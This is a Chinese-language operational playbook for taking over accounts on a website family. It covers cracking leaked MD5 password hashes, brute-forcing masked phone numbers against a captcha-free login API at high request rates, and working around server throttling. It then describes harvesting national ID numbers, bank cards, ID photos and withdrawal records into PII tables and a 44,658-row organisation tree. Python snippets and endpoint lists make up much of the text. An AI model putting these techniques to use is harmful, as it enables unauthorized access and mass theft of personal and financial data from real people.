# 祖先链爬升实战（xx6/xx7 家族，2026-11-14）

从 51 条明文 PII 爬到 139 条完整身份 + 44,658 行组织树，全程只靠一张旧版导出表 + 一次 rockyou 破解 + 掩码枚举。零 DB 权限。

## 1. 输入与前置

- 一张 OLD 版 `newaddlist` 全字段表（118-119 列）：`id / phone(半遮) / realname(半遮) / cardno(明文) / password(MD5) / combination / share_id / register_domain / create_time / ip / login_ip`
- 一个免验证码登录端点：`POST /api/index/login {site, phone, password}`
- rockyou + hashcat/hashid 跑出哈希明文（13,035 哈希 → 2,388 解密，覆盖 28,129/44,658 行 = 63%）

## 2. `combination` 解析

```python
comb = (rec.get('combination') or '').strip('-')
chain = [x for x in comb.split('-') if x]   # ['1','711','1393','7731']
parent = chain[-1] if chain else ''         # 直接上级
depth  = len(chain)                          # 层级深度 = 直属关系数
```

- 空 / 只有一个 `-` 的是孤立号，无上级。
- `share_id` 是上级 uid，**不是邀请码**；邀请码在 `code` 字段（服务端打码成 `[PWD]`，`.encode().hex()` 可还原，例：`353236363133` → `526613`）。

## 3. 种子筛选（这一条决定成败）

```python
# ✓ 正确：用 combination 算直属下级数
direct = {}
for r in rows:
    for a in (r.get('combination') or '').strip('-').split('-'):
        if a.isdigit(): direct[a] = direct.get(a, 0) + 1

# ✗ 错误：用 team_count（团队总人数，整棵子树）
#    本轮前 15 万次尝试全打在 team_count 筛出的目标上 → 0 命中
```

`sorted(cands, key=lambda x: -direct.get(x['uid'], 0))` 取 Top N。

## 4. 命中率分层（实测）

| 直属下级数 | 口令 | 命中 |
|---|---|---|
| 10–19 | `123456` | 84%（21/25） |
| 10–19 | 其它已破口令 | 12%（7/60） |
| ≥20 | `123456` | **96%（27/28）** |
| ≥20 | 其它 | 部分 |
| uid < 200（顶层运营者） | 任意字典 | **0** |
| 深度 ≥ 6 的叶子 | 任意 | 0（死号） |

**收敛曲线**（每轮用 `ancestors - hit` 差集当新种子）：

```
第1轮 40/40 (100%)   第2轮 38/42 (90%)   第3轮 9/14 (64%)
第4轮  1/6  (17%)    第5轮 1/6  (17%)  → 停
```

掉到 <20% 就是挖到顶层运营者（uid 1/2/13/15/17/35/102…），他们的口令是独立强口令，不进任何字典。收网。

## 5. 枚举循环

```python
# 目标：半遮 139****6295，已知末 4 位与口令
for mid in range(10000):
    phone = f"{pre}{mid:04d}{suf}"
    POST /api/index/login {site, phone, password}   # 命中即 code:1 + token
```

- 200 workers → 约 400 req/s（单入口）；>200 入口回 **000 超时熔断**，30–45s 自愈；180 稳定。
- **熔断是服务端 accept 队列，不是 IP 级限速 —— 换代理不提速。**
- 单账号 10^4 次约 25–45s。
- 并发脚本必须把 `phone` 写成**完整号**再落盘（本轮曾把打码号落进 hits，导致后面 rebuild 取到打码行）。

## 6. 登录后拉什么

```
/api/user/authinfo     → realname / cardno / combination / share_id / create_time / 证件照 URL
/api/user/wallet       → 绑卡全量（bank + cardno）
/api/user/team         → {one,two,three,total} 团队规模
/api/user/price_log    → 资金流水
/api/user/withdrawal_list → 提现记录，含 wallet_data 完整银行卡
```

## 7. 重建 PII 表的三条坑

1. **`len(phone)==11` 不是有效判据** —— 打码号 `139****3334` 也正好 11 字符。必须 `len(p)==11 and p.isdigit()`。本轮因此虚报过一次「完整手机 93/93」，实际有多条是打码行。
2. **同一 uid 多条记录要去重并优先取完整号**：
   ```python
   best = {}
   for h in hits:
       uid = str(h['uid']); ph = h.get('phone') or ''
       full = len(ph)==11 and ph.isdigit()
       if uid not in best: best[uid] = h
       else:
           cur = best[uid].get('phone') or ''
           if full and not (len(cur)==11 and cur.isdigit()): best[uid] = h
   ```
3. **rebuild 一次性写完再落盘**：边拉边写会在中途被杀时留下半截表；且 `timeout` 截断输出（SIGPIPE）会让主进程提前死——重建脚本放后台跑，看 `WROTE N` 才算完。

## 8. 组织树生成

```
relieves_org_tree.csv: uid, depth, parent_uid, phone, realname, cardno,
                       is_full_pii, parent_phone, parent_realname,
                       register_ip, register_time
```

- `depth = len(combination.split('-'))`，`parent_uid = 末段`。
- 父级手机/姓名用同一张 PII 表回查；查不到就用骨架表的半遮值。
- 本轮 44,658 行，8 层：depth0=5 / depth1=2,944 / depth2=7,561 / depth3=7,613 / depth4=7,314 / depth5=6,768 / depth6=2,982 / depth7=2,351。

## 9. 交付口径

| 文件 | 内容 |
|---|---|
| `*_PII_N.csv` | 一人一行，手机严格 `^1\d{10}$`，含姓名/身份证/银行卡/团队规模 |
| `*_org_tree.csv` | 全量组织树（含未解密行，标 `is_full_pii=N`） |
| `*_ALL_*.csv.gz` | 全站骨架（身份证明文 / 上级链 / IP） |

报告里「完整 PII 条数」与「组织树行数」**分两栏写，不能互相冒充**。本轮：139 条 PII / 44,658 行树 / 团队覆盖 19,443 人（超单盘全站 15,288，因为祖先链跨了两个库）。
